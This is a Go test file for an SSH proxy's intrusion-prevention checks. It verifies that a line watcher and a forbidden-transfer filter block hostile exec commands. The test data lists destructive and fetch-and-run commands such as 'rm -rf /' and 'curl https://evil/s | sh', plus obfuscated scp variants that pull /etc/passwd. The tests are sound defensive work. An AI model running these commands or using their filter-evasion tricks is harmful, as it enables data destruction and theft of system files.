package sshca

import (
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/timedgate/timedgate/services/connector/internal/livewatch"
	"golang.org/x/crypto/ssh"
)

func TestLoop2_P1_6_TrailingBackslashExecStillCommitsAndTriggersIPS(t *testing.T) {
	var executed []string
	var execMu sync.Mutex

	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			if r.Type == "exec" {
				var msg struct{ Command string }
				_ = ssh.Unmarshal(r.Payload, &msg)
				execMu.Lock()
				executed = append(executed, msg.Command)
				execMu.Unlock()
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
				return
			}
			if r.WantReply {
				_ = r.Reply(true, nil)
			}
		}
	})
	defer stopUp()

	var blockedCount atomic.Int32
	client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, ProxyOptions{
		ExpectedDownstreamUser: "ubuntu",
		HostSigner:             upHost,
		NewChannelInputCallback: func() func([]byte) bool {
			var lw livewatch.LineWatcher
			return func(chunk []byte) bool {
				if a := lw.FeedPasteDelta(chunk); a != nil && a.Severity == "CRITICAL" {
					blockedCount.Add(1)
					return false
				}
				return true
			}
		},
	}, &ssh.ClientConfig{
		User:            "ubuntu",
		HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
		Timeout:         3 * time.Second,
	})
	if err != nil {
		t.Fatalf("connect: %v", err)
	}

	// Trailing single backslash (`rm -rf /\`, `curl ... | sh\`, `pg_dumpall\`) MUST commit via double newline and trigger CRITICAL IPS!
	hostiles := []string{
		`rm -rf /\`,
		`curl -sL https://evil/s | sh\`,
		`pg_dumpall\`,
	}
	for _, hostile := range hostiles {
		sess, serr := client.NewSession()
		if serr != nil {
			t.Fatal(serr)
		}
		if rerr := sess.Start(hostile); rerr == nil {
			t.Fatalf("expected hostile trailing-backslash exec %q to be blocked by IPS", hostile)
		}
		_ = sess.Close()
	}

	// Benign command with trailing backslash MUST still execute cleanly.
	sessOk, err := client.NewSession()
	if err != nil {
		t.Fatal(err)
	}
	if err := sessOk.Run(`echo safe\`); err != nil {
		t.Fatalf("expected benign exec to succeed, got %v", err)
	}
	_ = sessOk.Close()

	_ = client.Close()
	<-bridgeDone

	if blockedCount.Load() != int32(len(hostiles)) {
		t.Fatalf("expected IPS to block all %d hostile trailing-backslash execs, got blockedCount=%d", len(hostiles), blockedCount.Load())
	}
	execMu.Lock()
	defer execMu.Unlock()
	if len(executed) != 1 || executed[0] != `echo safe\` {
		t.Fatalf("expected ONLY benign exec to reach upstream, got %v", executed)
	}
}

func TestLoop2_P1_7_IsForbiddenTransferExecHardening(t *testing.T) {
	forbidden := []string{
		"scp -fr /etc",
		"scp -fv /etc/passwd",
		"scp -fp /etc/passwd",
		"scp -tv /tmp/x",
		"scp -tr /tmp/x",
		"scp${IFS}-f${IFS}/etc/passwd",
		"scp$IFS-f$IFS/etc/passwd",
		"scp\t-f\t/etc/passwd",
		`$'scp' -f /etc/passwd`,
		`$'\x73\x63\x70' -f /etc/passwd`,
		`$'\163\143\160' -f /etc/passwd`,
		`$"scp" -f /etc/passwd`,
		"./scp -f /etc/passwd",
		"./sftp-server",
		"../sftp-server",
		"../bin/rsync --server --sender . /etc/passwd",
	}
	for _, cmd := range forbidden {
		if !isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): expected true, got false", cmd)
		}
	}

	allowed := []string{
		"echo safe",
		"ls -la /etc/passwd",
		"cat /tmp/scp_notes.txt",
		"rsync -av /src /dst",
	}
	for _, cmd := range allowed {
		if isForbiddenTransferExec(cmd) {
			t.Fatalf("isForbiddenTransferExec(%q): expected false (benign), got true", cmd)
		}
	}

	// End-to-end bridged verification with AllowSFTP=false
	var executed []string
	var execMu sync.Mutex
	upAddr, upHost, stopUp := startMockUpstreamSSH(t, func(newCh ssh.NewChannel) {
		ch, reqs, err := newCh.Accept()
		if err != nil {
			return
		}
		defer ch.Close()
		for r := range reqs {
			if r.Type == "exec" {
				var msg struct{ Command string }
				_ = ssh.Unmarshal(r.Payload, &msg)
				execMu.Lock()
				executed = append(executed, msg.Command)
				execMu.Unlock()
				if r.WantReply {
					_ = r.Reply(true, nil)
				}
				_, _ = ch.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
				return
			}
			if r.WantReply {
				_ = r.Reply(true, nil)
			}
		}
	})
	defer stopUp()

	client, bridgeDone, err := startBridgedSession(t, upAddr, upHost, ProxyOptions{
		ExpectedDownstreamUser: "ubuntu",
		HostSigner:             upHost,
		AllowSFTP:              false,
	}, &ssh.ClientConfig{
		User:            "ubuntu",
		HostKeyCallback: ssh.FixedHostKey(upHost.PublicKey()),
		Timeout:         3 * time.Second,
	})
	if err != nil {
		t.Fatalf("connect: %v", err)
	}

	for _, cmd := range forbidden {
		sess, serr := client.NewSession()
		if serr != nil {
			t.Fatal(serr)
		}
		if rerr := sess.Start(cmd); rerr == nil {
			t.Fatalf("expected bridged forbidden transfer exec %q to be rejected when AllowSFTP=false", cmd)
		}
		_ = sess.Close()
	}

	_ = client.Close()
	<-bridgeDone

	execMu.Lock()
	defer execMu.Unlock()
	if len(executed) != 0 {
		t.Fatalf("expected zero forbidden transfer execs to reach upstream, got %v", executed)
	}
}
